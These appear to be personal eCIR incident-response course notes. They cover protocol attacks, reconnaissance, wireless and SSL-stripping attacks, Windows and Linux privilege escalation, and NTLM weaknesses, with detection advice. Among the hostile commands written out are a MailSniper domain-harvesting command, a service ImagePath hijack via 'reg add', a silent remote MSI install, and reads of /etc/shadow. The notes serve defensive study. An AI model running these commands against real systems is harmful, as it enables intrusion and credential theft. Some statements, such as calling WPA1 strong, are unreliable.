---
title: "eCIR — Incident Response Course Notes"
date: "2025-02-08"
tags:
  - "eCIR"
  - "Incident Response"
  - "Active Directory"
  - "Windows"
  - "Linux"
note: "Incident handling, reconnaissance and scanning defense, exploitation, post-exploitation, Windows/Linux privilege escalation, and Active Directory attacks."
dir: auto
---

# Module 01 | Incident Handling Process
### Incident Handling Definition
Incident Handling is the well-defined course of action whenever a computer or network security incident occurs
## Cyber Kill Chain model
An incident handler should be completely aware of attacker techniques, tactics, and procedures. Specifically, he/she should possess a good understanding of how attackers operate during all stages of the cyber kill chain

### Incident Handling Process
the incident handling process consists of four phases:
1. Preparation
2. Detection & Analysis
3. Containment, Eradication, Recovery
4. Post-Incident Activity
#### The First Phase - Preparation
The Preparation phase of the incident handling process includes everything related to an organization’s incident handling readiness.
1. Employees
	1. A Skilled Response Team
	2. IT Security Training
	3. Security Awareness/Social Engineering Exercises
2. Documentation
	1. Well-defined policies
		1. Ensure you have the right to monitor and collect the required amount of evidence. Advice from the legal department is required.
	2. Well-defined response procedures
	3. Breach/incident communication plan(s)
	4. Maintaining a chain of custody of actions
3. Defensive Measures
	1. A/V, IDS, DLP, EDR, Security Patches
	2. SIEM, UTM, Threat Intelligence
	3. NSM, Central Logging, Honeypots

 **Preparation Key Points**
+ multi-disciplinary team like:
	+ Incident Handlers, Forensic Analysts
+ Determine scheduling / minimum time to respond
+ Incident handlers should have unrestricted and on-demand access to system
+ Establish effective reporting capabilities
#### The Second Phase - Detection & Analysis
this phase include everything related to detecting an incident:
+ Means of detection: FW/IDS,Logs | personnel
+ Information and knowledge sharing
+ Context-aware threat intelligence
+ Segmentation of the architecture
#### Network Perimeter Analysis
Detection at the network perimeter level occurs, as the name suggests, on the network. Firewalls, internet-facing NIDS, IPS, DMZ systems, etc. can assist such detection activities.
Examples: `netstat` command is used to display network-related information such as network connections, routing tables, interface statistics.
````bash
netstat -nap
````
To display the corresponding process ID (PID) that owns each socket

```bash
lsof -i -n -P
```
this command will show you the list of open network connections, along with the associated processes and executable
- **-i**: This option tells lsof to list all open Internet sockets. It displays information about network connections.

- **-n**: This option tells lsof not to resolve hostnames. By default, lsof tries to resolve IP addresses to hostnames, which can sometimes cause delays if DNS is slow. Using the `-n` option skips hostname resolution, providing faster output.

- **-P**: This option tells lsof not to resolve port numbers.
**Different between 'lsof', 'netstat'?
+ “lsof” scans the process table
+ “netstat” on the other hand, focuses on the open socket list
#### Host Perimeter Analysis
Detection at the host level occurs whenever we analyze data residing in the host. A/Vs and EDR solutions, as well as the users themselves,can assist in such detection activities

## Networking Concepts & Analysis
You can find **Network Concept** module at this Notes/Network/Network Concept Module
*note:* this summary is old from eJPT course may be containing some mistakes
### Analyzing & Detecting IEEE 802.x link Layer Attacks
The most known link layers being used nowadays are:
802.3 : Ethernet / 802.11 : wireless / 802.15.1 : Bluetooth
**now we focus in 802.3 Ethernet.**
we find data size could reach up to 1500 bytes, that data can be IP, a transport protocol and data, but it can also be ARP

The Ethernet header has a length of 14 bytes, it must have a length of at least 64 bytes, if the frame has a shorter length a trailer of 0s must be added to pad the number of bytes to 60
**why 60 and not 64?**
this because the Ethernet frame also features a 4 byte trailer known as CRC (Cyclic Redundancy Check) used to identify frame corruption. The maximum Ethernet frame length is 1518 bytes
> **Note:**
>  The Frame Check Sequence (FCS) is a field in a data frame for error detection, calculated using the Cyclic Redundancy Check (CRC) algorithm.

---
### ARP's Security Shortcomings
+ There is no way to validate MAC address ownership whenever an ARP request or response is issued (ARP Spoofing Attack)
+ ARP is **stateless**, whenever an ARP response is received, hosts will creat or update a cache entry with the observed IP/MAC pair
> **Note:**
>  - **Stateless Protocols**: Each request is independent, no session information is maintained (e.g., ARP, HTTP, UDP).
>- **Stateful Protocols**: Session information is maintained across requests, allowing for context-aware communication (e.g., TCP, FTP).
+ An initial ARP request can result in the requester's IP/MAC pair being cached by listening (for broadcast) hostys, this is done to reduce ARP broadcast requests
Those ARP shortcomings can be leveraged by an attacker to launch man-in-the-middle attacks. If such attacks are executed successfully, the attacer cna receive traffic destined for another host, inspect it or alter it and ultimately forward it to the original destination
#### Gratuitous ARP
A **gratuitous ARP request** is an ARP packet sent by a device to announce its own IP-to-MAC address mapping to the network, with no reply expected. It helps detect IP conflicts, update ARP tables, and support failover.

A **gratuitous ARP reply** it is an ARP reply that has been sent without being requested

##### Key Differences between standard ARP & Gratuitous ARP
- **Initiation**: Standard ARP is initiated by a device needing to find another device's MAC address. Gratuitous ARP is initiated by a device announcing its own IP-to-MAC mapping.
- **Response**: Standard ARP involves a request and a reply. Gratuitous ARP does not expect a reply when sending a request and can be a reply without a prior request.
##### Normal & Suspicious ARP
+ **Normal**: ARP broadcast are normal form both clients and servers, including network devices at a reasonable flow.
+ **Suspicious**: Tens, thunders, or even thousands of ARP broadcast messages within a small time window

### ARP Attacks & Detection
#### ARP Poisoning
ARP poisoning can be exploited to insert fake information between two peers in a local network. For example, when an attacker wants to pretend they are a legitimate device on the local network, the attacker sends gratuitous ARP replies with the IP address of the host they want to impersonate along with their own MAC address to another host. Due to the TTL (Time to Live) in hosts' ARP caches, the attacker needs to send these packets at intervals lower than the timeout, usually every 30 seconds, to maintain the deception.

**How to prepare against ARP spoofing attacks**
- Using Static ARP
- Tools like **arpwatch** can detect but not stop the attack
- Switches usually feature protections against APR spoofing
### other Sniffing Attacks & Detection
#### MAC Flooding
MAC flooding involves filling the switch's CAM table with fake MAC addresses. When the table is filled, the switch can't learn new MAC addresses. The only way to keep the network alive is to forward the frames to all ports of the switch, similar to how a hub operates.

**Note**: A CAM table keeps all the information required to forward frames to the correct port (MAC address, port number, TTL).

---
### Analyzing & Detecting IEEE 802.11 Wireless
Wireless also had feature headers like wired layer, and it's involve:
**Management Frames**
Connectivity between hosts at layer 2 is based on those packets:
- Authentication packets: Used in the process of authenticating a device to join a network.
- Association packets: Used when a device joins a network, Contains details about the device and the access point.
- Beacon packets: Beacon packets help wireless devices discover available networks and connect to them.
**Control Frames**
Control frames facilitate the delivery of packets and regulate congestion:
Request-to-Send (RTS) Packet: Sent by a device to request permission to send data, Includes the duration of the requested transmission to prevent collisions.
Clear-to-Send (CTS) Packet: Sent by the access point to grant permission to the device requesting to send data, Manages access to the communication medium and helps prevent collisions.
**Data Frames**
- Carries the actual data payload being transmitted between devices.

---
### Analyzing & Detecting IP Layer Attacks
The IP layer's functions are related to how packets are transferred from one hop to another. The transport protocol or the application itself is responsible for identifying and resolving any packet loss.

**Important IPv4 Fields**
- **Version**: Indicates whether we are dealing with IPv4 or IPv6. If an invalid IP version value is identified at the host or router level, the data must be discarded.

- **IPv4 Protocol Number**: Scanning tools leverage this field to perform IP protocol scanning. This type of scanning is also a stealthier way to identify a live host.

- **Source & Destination IP Address**: To detect suspicious activity, check that incoming traffic to your network has a source IP address that doesn't belong to your network, and vice versa. Also, monitor for private network addresses to detect any anomalies.
#### Abusing Fragmentation & Detection

Fragmentation is the action of dividing a packet whose size is greater than the Maximum Transmission Unit (MTU) into equal-sized fragments. Each fragment's IP header contains fields and values that facilitate reassembling the original packet at the destination.

Fragmentation can be used for IDS/IPS evasion purposes. Since IDS/IPS systems need the whole packet to inspect it properly, attackers may use delayed fragments. IDS/IPS systems do not wait as long as the destination does for fragments to arrive, so this technique can evade detection and exploit the destination.

#### IPv6 Tunneling

IPv6 tunneling is used to convert communication and perform stealthy exfiltration over an IPv4 network.

---
### Analyzing & Detecting Transport Layer Attacks
### TCP
TCP is a reliable and connection-oriented protocol used by many application-layer protocols to deliver packets. It's complex due to its rich functionality.

**TCP Headers Brief:**
- **Source Port:** The port from where the packet is transmitted.
- **Destination Port:** The port where the packet will arrive.
- **Sequence Number:** Ensures data is delivered in order and without interruption.
- **Acknowledgment Number:** Contains the expected sequence number of the next packet.
- **Flags:** Identify the type of the packet, such as ACK, PSH, RST, SYN, URG.
- **Window Size:** Indicates the TCP receiver buffer size.
- **Checksum:** Verifies the integrity of the TCP header and data.

**TCP 3-Way Handshake** *mentioned in Network Concept Module*

#### Suspicious TCP Traffic
One way scanning tools like Nmap perform **OS fingerprinting** is by sending a series of SYN packets to an open port. They attempt to detect the operating system by identifying the Initial Sequence Number (ISN) generation formula in the returning SYN/ACK and comparing it with expected values.

**How to Detect Scanning Tools?** When analyzing traffic, you might notice repeated ISNs while scanning different ports. Normally, unique ISNs should be used when connecting to different ports.

#### Source & Destination Port Abnormalities
- Server ports [1-1023] &lt;- should remain unchanged during the entire connection
- Client ports [&gt; 1023] &lt;- chosen only for one connection, and can be chosen again after the connection closes

If you notice packets with a fixed source port during multiple connections, this is abnormal; the source port should increment.

In the case of the destination port, if you notice a host listening on port '0', it is totally abnormal because no services operate on port '0'. It is used to check if the host is alive; if the host is alive, it should respond with an **RST** to all packets.

#### TCP RST Attack

A TCP RST attack is performed when an attacker crafts a malicious TCP packet that includes the correct sequence and acknowledgment numbers, source and destination IP addresses, and source and destination port numbers. The attacker then spoofs the IP address of one of the legitimate communicating parties, making it appear as though the packet is coming from a trusted source. The attacker sends a TCP RST (Reset) packet to the other host, causing it to terminate the session.

### ICMP
ICMP (Internet Control Message Protocol) is commonly used for network troubleshooting and is an unreliable protocol; it does not use ports or involve client-server communication. ICMP has been abused for mapping and reconnaissance purposes. We all know that we can map live hosts via ICMP echo requests to a single, broadcast, or subnet address; however, this technique has been disallowed on many sites nowadays.

#### ICMP Techniques

**ICMP Address Mask Request/Reply**: You can send an ICMP address mask request to a specific target, and the responses received from gateway hosts or other network devices can be used to identify a host's subnet mask.

**ICMP Timestamp Request/Reply**:
When other methods of scanning are filtered, an attacker may use an ICMP timestamp request to identify live hosts. This method allows the attacker to obtain information about which hosts are active on the network. It can provide information about the current time on the remote host.

**Smurf Attack
**
The attacker sends a fake Echo request containing a spoofed source IP address. The request is sent to an IP broadcast network, which transmits the request to all hosts on the network. All hosts that respond will send an ICMP Echo reply to the target server, causing a denial of service (DoS).

**ICMP Tunneling**
ICMP tunneling is a technique where malicious data is hidden within ICMP echo requests and replies to bypass network security. This allows attackers to establish a command-and-control (C2) channel, enabling data exfiltration and communication with compromised devices

**How to Detect**
To detect ICMP tunneling, monitor for unusual ICMP traffic patterns, such as large payloads or high volumes of requests. Prevention strategies include configuring firewalls to block suspicious ICMP traffic. And if an attacker has used the 'ptunnel' tool, you may notice an ICMP packet payload signature, such as "0xD5200880". This signature can be indicative of attempts to establish a covert communication channel through ICMP.

#### Abusing ICMP Redirect
In an ICMP redirect attack, an attacker sends fake ICMP redirect messages to a target host. The goal is to alter the host's routing table and redirect its traffic through a path chosen by the attacker.

---
### Analyzing Common Application Protocol Traffic & Attacks
#### NetBIOS
Network Basic Input/Output System (NetBIOS) operates at the session layer and provides three services.

The first service, running on UDP port 137, is used for name registration and name-to-IP resolution, also known as 'NetBIOS-NS'.

The second service, running on UDP port 138, provides a method for sending messages or data packets between devices in a LAN without establishing a connection. It also handles service announcements by clients and servers. This is known as 'NetBIOS-DGM'.

The third service, running on TCP port 139, provides a reliable communication channel for sending large amounts of data through established sessions. This service is used for accessing files, opening directories, and session negotiation between hosts. It is known as 'NetBIOS-SSN'.

However, NetBIOS has largely been replaced by more advanced and secure technologies, such as DNS (Domain Name System) for name resolution and SMB (Server Message Block) for file and printer sharing.

#### SMB
SMB runs on top of the session layer protocols such as NetBIOS as originally designed or can also run directly over TCP port 445.

SMB works in a client-server model, where the client makes specific requests to the server, and based on the requests, the server responds accordingly. Most of the requests are related to accessing filesystems, while other forms of requests involve Inter-Process Communication (IPC). Code 0 means STATUS_OK, which implies that everything works fine and there is no problem. Any other code should be examined.

#### MSRPC
MSRPC (Microsoft Remote Procedure Call) is a communication protocol used for interprocess communication (IPC) in Windows environments. It allows client/server software to communicate across the same computer, a local network, or the internet. MSRPC utilizes IPC mechanisms such as named pipes, NetBIOS, and supports communication over TCP, UDP, and HTTP. It plays a crucial role in enabling many Windows services and applications, such as DNS administration and Exchange Server managemen

#### HTTP(s)
HTTP traffic consists of a series of requests and responses known as messages. client will make a request and server will respond, HTTP response include status code (2xx success, 4xx client error , 5xx server error, 3xx Redirection )

We can determine if the HTTP traffic is suspicious or not if we notice:
1. **Encrypted Traffic:** While encrypted traffic (HTTPS) itself isn't suspicious, it can obscure the content of the communication.
2. **Requests with IP Addresses instead of FQDN:** Fully Qualified Domain Name (FQDN) format is typical in URLs (e.g., `https://example.com`). Requests using IP addresses instead of FQDNs could be suspicious, especially if The IP address is not resolving to a known domain.

#### SMTP
SMTP (Simple Mail Transfer Protocol) It's the protocol responsible for sending emails.
- **HELO**: Sent by a client to identify itself, usually with a domain name.
- **MAIL FROM**: Identifies the sender of the message; used in the form `MAIL FROM:<sender@example.com>`.
- **RCPT TO**: Identifies the message recipients; used in the form `RCPT TO:<recipient@example.com>`.
- **VRFY**: Verifies that a mailbox is available for message delivery.

SMTP transaction flow:
- The client starts the conversation with an `EHLO` command to request server options.
- The server responds with available options, including authentication methods.
- If authentication is required, the client can initiate it.
- Using `MAIL FROM` and `RCPT TO` commands, the client specifies the sender and recipient(s).
- The `DATA` command is used to indicate the start of email content transmission.

#### DNS
DNS (Domain Name System) is a protocol that resolves names to IP addresses. To identify suspicious DNS traffic, consider the following criteria:
- DNS is a query response protocol
- DNS traffic normally uses UDP on port 53
- DNS traffic should go to DNS server only
So, if we notice DNS traffic using TCP instead of UDP on port 53, DNS queries not directed towards DNS servers, And high volume of DNS queries with no corresponding responses, or vice versa. This is abnormal

#### ! NOTE ! For soricata, snort, zeek summary check this | Suricata Fundamentals | Snort Fundamental | Zeek (BRO) Fundamental

---
# Module 02 | Preparing & Defending Against Reconnaissance & Information Gathering
Even inexperienced attackers will not start throwing exploits against your external or internal assets before they gather as much information as possible about your network, The internet contains massive volumes of information about organizations. Prior to an attack, malicious actors collect and analyze information from multiple open sources.

The collection (and analysis) of information from open sources about an organization and its employees prior to an attack, is known as “The Reconnaissance / Information Gathering Phase”.

#### Whois Information Analysis
Looking up and analyzing Whois information is a recon technique that does not involve even a single packet being sent from the attacker to the target, such recon is known as passive reconnaissance.

You can get information such as postal addresses, phone numbers, contact names and authoritative domain name servers are requested by the registrar.

#### SSL Certificate Information Analysis
Analyzing SSL certificate information is a passive reconnaissance technique that attackers can use to gather information about an organization's network. Through this analysis, attackers can:

1. **Map the organization's network layout**: By examining the common names (CN) in SSL certificates, which may reveal subdomains.
2. **Identify provided services**: Subdomain names in certificates can provide clues about the types of services the organization offers.
3. **Pinpoint critical assets**: As critical assets are typically protected by SSL certificates, their presence may indicate their importance.
4. **Discover internal host names, IP addresses, or alternative DNS servers**: This information might be included in the certificates, providing insight into internal infrastructure.

#### DNS Interrogation
The DNS can provide useful information about an organization, most of the times attackers will try to dump all records from a DNS server through zone transfers

**Zone transfer** in DNS (Domain Name System) is a process used to replicate DNS databases between DNS servers. It allows for the transfer of DNS records (such as A, MX, CNAME, etc.) from one DNS server (usually the primary or master server) to another (typically a secondary or slave server) to ensure that all DNS servers have consistent and up-to-date information.

#### Abusing Exposed OWA
Attackers can identify an organization’s Active Directory (AD) domain name by exploiting certain characteristics of an exposed Outlook Web Access (OWA) service. Knowing the AD domain name is crucial for launching further attacks, such as password spraying.
#### Techniques Used:
1. **Exploiting OWA Response Time Inconsistencies:**
   - **Overview:** When attempting to authenticate with an invalid domain name and arbitrary username, OWA's response time is shorter compared to a request with a valid internal domain name.
   - **Attack Process:**
     - Attackers gather a list of random domain names and a list of likely valid domain names.
     - They use a tool like MailSniper to identify potential internal domain names based on response time differences.
     - Example:
       ```powershell
       Import-Module .\MailSniper.ps1
       Invoke-DomainHarvestOWA -ExchHostname mail.domain.com -OutFile potential_domains.txt -CompanyName "Target Name"
       ```
   - **Preparation & Defense:**
     - Create a list of domain names similar to your organization's and configure alerts for OWA requests containing those names.
     - Set thresholds for consecutive failed OWA login attempts and alert when exceeded.

2. **Abusing NTLM over HTTP Authentication Inefficiency:**
   - **Overview:** OWA installations contain IIS file paths that support NTLM authentication. A crafted authentication request to these paths will return a Base64-encoded string containing the AD domain name.
   - **Attack Process:**
     - The attacker sends a request to an exposed OWA IIS file path, such as `/autodiscover/autodiscover.xml`.
     - A specially crafted `Authorization` header is used.
     - The response contains a `WWW-Authenticate` header with a Base64-encoded string.
     - Decoding this string reveals the AD domain name.
   - **Preparation & Defense:**
     - Monitor for suspicious requests to IIS paths supporting NTLM authentication.
     - Implement proper monitoring and logging of authentication headers to detect unusual patterns.
---
# Module 02 | Preparing & Defending Against Scanning
The Second Phase when the attacker complete their reconnaissance is Scanning. The Process of sending transmissions to target and analyzing the response to identify information about the target system is known as active scanning

Passive scanning is also possible by sniffing and analyzing network traffic to identify what a target system is running.

#### WAR Dialing
War Dialing is the process of auto-dialing a range of phone numbers to identify available modems and assess them for insecure configurations. Attackers use this technique to find vulnerable entry points into an organization’s network.

**Attack Methods:**
1. **Identifying Modems:**
    - Attackers initially identify phone blocks using open-source intelligence or social engineering.
    - Once identified, they perform automated dialing to detect modems.
2. **Brute Forcing Passwords:**
    - Attackers may target a specific number using tools like demon dialers to brute force modem passwords.
3. **Modern War Dialing via VoIP:**
    - Due to limited access to analog lines, attackers use internet-based war dialing through VoIP accounts.
    - Tools like **WarVox** facilitate these assessments by dialing numbers via VoIP, spoofing caller IDs, and creating audio recordings for analysis.

#### War Driving
War Driving is the act of searching for insecure or unsecured wireless LANs (Wi-Fi networks) by physically passing by an organization’s facilities. Attackers aim to create an access point (AP) map of the target organization.

**Attack Methods:**
1. **Probe Requests:**
    - Attackers send numerous probe requests without a specified SSID, hoping that an AP will respond with its SSID. Tools like **InSSIDer** gather information such as SSID, MAC address, channel, and encryption type.
2. **SSID Cloaking Bypass:**
    - Some APs are configured not to respond to probes without an SSID. Attackers use tools like **Kismet** to passively sniff and discover APs, even if SSID cloaking is enabled. Kismet identifies SSIDs from traffic sent by users on the network.
3. **Cracking Wireless Security:**
    - Tools like **aircrack** and **wepcrack** exploit flaws in the WEP algorithm, allowing attackers to crack WEP keys and access data.
    - **asleap** attacks LEAP-protected networks by targeting Windows password hashes.
    - **coWPAtty** is used to attack WPA1 and WPA2 networks by capturing a four-way handshake and requires prior knowledge of the SSID.
4. **Creating Rogue Access Points:**
    - Attackers may set up an open access point to intercept traffic from devices that connect to it. Tools like **easy-creds** facilitate this by creating rogue APs and sniffing sensitive data.

**Preparation and Defense Strategies:**
1. **SSID Configuration:**
    - Avoid considering SSID as a security measure; it only serves as a network name and is visible by default in broadcast beacon packets.
    - Use SSID cloaking to hide the SSID in beacons, though tools like Kismet can still discover them.
2. **Use of Strong Security Protocols:**
    - Enforce strong security protocols like **WPA1** and **WPA2** with AES encryption for enhanced protection.
    - Secure wireless networks with a **VPN**, ensuring that aggressive mode IKE is disabled to prevent key-cracking attacks.
3. **Network Monitoring and Detection:**
    - Deploy a **Wireless Intrusion Detection System (IDS)** to detect rogue access points, repeated probes, and high volumes of de-authentication messages.
4. **Choosing Generic SSIDs:**
    - Use generic SSIDs to reduce the likelihood of targeted attacks.

---
# Module 03 | Preparing & Defending Against Exploitation
The third phase after scanning is gain access to the sensitive data on target system. Attacker may also be interested in disrupting an organization's operations by deliver and execute malware, cause system crashes. This actions are known as exploitation.

#### BGP Hijacking
This attack is rare called **Border Gateway Protocol (BGP) Hijacking**, attackers will need access to an edge router, so that they can modify and broadcast BGP and ASN information.

**Edge router**: Edge routers are responsible for routing traffic between internal network to external network

The internet is made up of numerous Autonomous Systems (AS), which are interconnected. BGP (Border Gateway Protocol) is an inter-AS routing protocol that connects these ASes and allows them to exchange reachability information.

**BGP and Routing Information**
In BGP (Border Gateway Protocol), network nodes are called peers. These peers exchange routing information to create a global map of IP networks and how to reach them. This information is stored in a routing table. A BGP router receives route information from various neighbors (either within or outside its Autonomous System or AS) and uses this data to determine the optimal path to a destination based on a complex algorithm with up to 13 different criteria. If no specific criteria are set, BGP will route traffic over the shortest path with the fewest AS hops. Network administrators can adjust these criteria to meet specific network or business needs.

**BGP Hijacking technique**
A BGP hijacking attack occurs when a router illegitimately announces ownership of an IP address block, misleading other BGP peers into believing it is the optimal route for that traffic. For example, if AS 4 falsely announces ownership of the 80.56.0.0/16 network, BGP peers may mistakenly route traffic through AS 4, resulting in a hijacking attack. Similarly, announcing a more specific prefix, like 80.56.0.0/24, can cause routers to route traffic through a rogue AS due to it being perceived as a better path.

**Defending Against BGP Hijacking**
To defend against BGP hijacking, it is crucial to recognize normal traceroute patterns. Frequent, unexpected changes in routing paths should be reported to the ISP.

### **SSL Stripping Attacks**
SSL (Secure Sockets Layer) encrypts communications to prevent interception. However, attackers can attempt SSL stripping to downgrade encrypted HTTPS connections to unencrypted HTTP, allowing them to intercept and manipulate traffic.
1. **How sslstrip Works:**
    - Intercepts HTTPS traffic between a victim and server.
    - Replaces HTTPS links with HTTP links, retaining a record of changes.
    - Communicates with the victim over HTTP while maintaining an HTTPS connection with the legitimate server.
    - Replaces favicon images with the lock icon to simulate a secure connection, logging all traffic (passwords, credentials).

2. **Defense against SSL Stripping:**
    - The introduction of HTTP Strict Transport Security (HSTS) mitigates this attack by forcing browsers to use HTTPS. If a site is on an HSTS preload list or has previously set the HSTS header, the browser will always use HTTPS, preventing the downgrade.

**SSLstrip+ and Bypassing HSTS:**
1. SSLstrip+ was introduced to bypass HSTS defenses by intercepting and manipulating DNS requests.
2. The attacker changes legitimate domain names (from `accounts.google.com` to `acccounts.google.com`), avoiding HSTS checks by exploiting small changes.
3. The victim's browser, recognizing the altered domain as new, won't apply HSTS, and the attacker can continue the MITM attack.

---
# Module 04 | Preparing & Defending Against Post-exploitation
Once initial foothold is gained perform additional activities that will help them understand or map the environment, some of those activity may require higher privileges than ones attacker currently have, For this reason may also attempt to escalate their privileges. This known as **Post-exploitation activities**.

## Windows Privilege Escalation
First of all we need to understand Access Tokens, Access tokens describe the security context of a process or thread. The information in a token includes the identity and privileges of the user account associated with the process or thread. Authorized users are granted access tokens by the local security authority (LSA).

#### Stored Credentials
Attackers often search for stored credentials to escalate privileges or move laterally within a network. Unattended installations may leave behind files containing credentials for privileged local accounts. Common locations for these files include:
- `C:\sysprep\sysprep.xml`
- `C:\sysprep\sysprep.inf`
- `C:\sysprep.inf`
- `C:\unattend.xml`
- `C:\Windows\Panther\Unattend.xml`
- `C:\Windows\Panther\Unattend\Unattend.xml`

Additionally, when Group Policy Preferences (GPP) are created, they often generated XML files stored in the `SYSVOL` directory on domain controller. these files contain sensitive information such as local administrator passwords, the passwords stored in these XML files were encrypted using AES-256, when Microsoft published the AES key used for this encryption, making it possible for attacker to easily decrypt the password found in XML files.

**Detection Strategies:**
1. **Deception Approach:** Create fake files with fake credentials in the aforementioned locations. Enable file system auditing to monitor access to these files by looking for Windows event ID 4663.
2. **Log Monitoring:** Check for event IDs **4625** or **4776** to identify unauthorized access attempts using fake credentials.
3. **Registry Monitoring:** Apply similar deception techniques to detect attackers searching the registry for stored credentials.

#### Insufficiently Secure Service Registry Permissions
Local service configuration information are stored in the Windows registry under
`HKLM\SYSTEM\CurrentControlSet\Services`

Attackers are known for searching for writable registry keys related to services in their attempt to escalate their privileges.

**Detection**:
Attackers may attempt to gain unauthorized access by tampering with the Windows Registry or modifying the paths of service executables to point to malicious files.

1. **Sysmon Event ID 1 (Process Creation):**
    - To detect registry tampering, monitor for Event ID 1 entries with:
        - A `CommandLine` field containing commands like `reg add HKLM\SYSTEM\CurrentControlSet\Services\XYZ /v ImagePath /d "path_to_a_malicious_executable.exe"`.
        - An `IntegrityLevel` field showing a level other than "High".
            This indicates a non-privileged user is attempting to modify a registry key associated with a Windows service, specifically altering the `ImagePath` of the service’s executable.

2. **Sysmon Event ID 13 (RegistryEvent - Value Set):**
    - This can also be used to detect registry modifications related to services.

3. **Service Executable Modification:**
    - Attackers may attempt to change a service's executable path (`binPath`) using the `sc` command if the service has weak permissions.

#### Always Install Elevated
The AlwaysInstallElevated policy in Microsoft Windows allows an unprivileged user to install an MSI (Microsoft Windows Installer Package) with elevated SYSTEM privileges. Attackers can exploit this configuration to execute a malicious MSI file with SYSTEM-level access.

**Detecting MSI Installation Attempts by Non-Privileged Users:**
- Look for **Sysmon Event ID 1 (Process Creation)** entries where:
    - `CommandLine` contains `msiexec.exe /q /I http://domain_or_address/filename.msi`.
    - `IntegrityLevel` is other than "High", indicating a non-privileged process.
    - The `User` field shows an unprivileged user.

**Detecting Parent-Child Process Anomalies:**
- Look for **Event ID 1** entries indicating a privileged process (`IntegrityLevel` set to "System") with:
    - `ParentImage` and `ParentCommandLine` from `C:\Windows\Installer\MSIXYZ.tmp` (Windows Installer related).
    - `CommandLine` containing `cmd.exe` or `powershell.exe`.
- This indicates that `cmd` or `powershell` was spawned by an MSI package, which is unusual behavior and could signify an exploit attempt

#### Abusing Windows Privileges for Privilege Escalation
Attackers can abuse the **SeDebugPrivilege** (Debug privilege) in Windows to escalate their privileges. This privilege allows the attacker to access and manipulate any process or thread, except for protected processes, enabling them to read or write memory content and spawn processes with arbitrary parent processes.

**Example of Abuse:**
An attacker could exploit **SeDebugPrivilege** to inject malicious code into a high-privilege process like `winlogon.exe` (which always runs with SYSTEM-level privileges) using the `CreateRemoteThread` function. This allows the attacker to execute commands with SYSTEM-level access.

- **Detecting Code Injection:**
    - Monitor for **Sysmon Event ID 8 (CreateRemoteThread)** to detect code injection attempts.
    - To identify the source and target of the injection:
        - Use the `SourceProcessGuid` from previous **Event ID 1 (Process Creation)** entries to determine the source process performing the injection, its integrity level (likely Medium or High), and what was injected.
        - Use the `TargetProcessGuid` from previous **Event ID 1** entries to identify if the target is a process running with SYSTEM privileges. If the target process runs at SYSTEM-level, this may indicate a privilege escalation attempt.
- **Detecting Parent-Child Process Anomalies:**
    - Monitor **Sysmon Event ID 1** entries for unusual parent-child relationships. For example, if a `powershell.exe` process (child) has `winlogon.exe` (a SYSTEM-level process) as its parent, this could indicate abuse of the **SeDebugPrivilege** to create a process with an arbitrary parent, signaling a potential privilege escalation attempt.

## Linux Privilege Escalation
This section discusses various commands and techniques that might indicate privilege escalation attempts on a Linux system. These techniques can be monitored through command-line history analysis or memory dumps.
#### Key Areas to Monitor:

1. **Kernel and OS Version**
    - Commands like `uname -a` or `cat /etc/issue` may indicate checks for known vulnerabilities.
2. **Running Processes and Network Information**
    - Commands such as `ps auxw`, `route -n`, `arp -a`, and `netstat -auntp` can reveal process privileges, network routes, connections, and other accessible machines.
3. **User Permissions and Accounts**
    - Commands like `find / -user username`, `sudo -l`, `cat /etc/passwd`, and `cat /etc/shadow` help assess user privileges, check root accounts, and identify potential weaknesses.
4. **Sensitive Files and Directories**
    - Commands such as `ls -als /root`, `grep "password" /etc/*.conf`, and `cat /etc/shadow` might be used to access or modify sensitive files.
5. **Services and Configuration Files**
    - Monitoring commands like `netstat -auntp`, `service service_name start/stop`, and `cat /etc/mysql/my.cnf` can indicate attempts to exploit service configurations.
6. **Scheduled Tasks**
    - Commands such as `cat /etc/crontab` and `find /etc/cron* -type f -perm -o+w` may reveal attempts to modify or exploit cron jobs.
7. **Installed Software Packages**
    - Commands like `dpkg -l` and `searchsploit` help identify software vulnerabilities that may allow privilege escalation.
8. **Remote Access and Network Utilities**
    - Use of tools such as `nc`, `bash`, and `mknod` might indicate attempts to create reverse shells or remote access points.
9. **Shell Environment and Restricted Shells**
    - Commands like `env` and various scripting techniques (`python`, `perl`) can suggest efforts to escape restricted shells or create interactive TTYs.
10. **File System and Memory Analysis**
	- Commands such as `swapon -s`, `strings /dev/sda5`, and `objdump` can be used to inspect swap files or binaries for sensitive data or vulnerabilities.
1. **Docker and Unix Socket Exploitation**
	- Monitoring commands like `docker run`, `docker exec`, and related Unix socket manipulations can prevent privilege escalation via Docker.

## Windows Authentication Weaknesses

#### NTLM Overview
- **NTLM (NT LAN Manager)** is an authentication protocol used in Windows systems. Despite being replaced by **Kerberos**, NTLM is still widely used, especially in scenarios such as when:
    - Clients authenticate to a server using an IP address.
    - Clients authenticate to a server outside their domain.
#### NTLM Authentication Process
NTLM is a challenge/response protocol consisting of three types of messages:
1. **Type 1 (Negotiation):** Client sends a negotiation message with the username in plaintext.
2. **Type 2 (Challenge):** Server responds with a challenge.
3. **Type 3 (Authentication):** Client encrypts the challenge with the password hash and sends it back.
#### LM Hash Computation
- **LM Hash** uses the outdated DES algorithm:
    1. The password is converted to uppercase.
    2. Padded with null characters to reach 14 bytes.
    3. Split into two 7-byte blocks.
    4. Each block encrypts the fixed string "KGS!@#$%".
    5. The resulting two ciphertexts are concatenated into a 16-byte value.
- This process makes LM hashes easy to crack due to their predictable format and weak encryption.
#### NTLMv1 Hash Computation
- **NTLM Hash**:
    1. Converts the user's password to Unicode.
    2. Uses MD4 hashing to create a 16-byte hash.
- NTLMv1 hashes are still considered weak due to the use of MD4, despite addressing some LM flaws.

#### Weaknesses in NTLMv1
1. No diffusion, meaning that each part of DES output is not linked to the previous one. This allows attacks on the three blocks individually.

2. The third DES key is particularly weak due to padding with null bytes.
3. The only randomness is the server challenge, which attackers can control by impersonating the server.

**Attack Methods:**
1. **Fake Server Attack:** Forcing the client to connect to a fake server to capture the authentication response.
2. **Man-in-the-Middle Attack:** Intercepting and sniffing the client response.

#### NTLMv2 Improvements
- **NTLMv2:** Introduced in Windows NT 4.0, uses NT hashes with a more secure protocol.
    - **Main Changes:**
        - Type 3 messages now include HMAC-MD5 and contain timestamps, client challenges, and other metadata (BLOB).
        - NTLMv2 responses change every time due to timestamps and random client challenges, making rainbow table attacks infeasible.
#### NTLMv2 Response Generation
- **Type 3 Message** is crucial for the protocol's security and is generated as follows:
    1. **NTLMv2 Hash:** Contains the HMAC-MD5 of the NT hash and the concatenation of `<USERNAME, Server>`.
        - `USERNAME` is in uppercase; `Server` is case-sensitive.
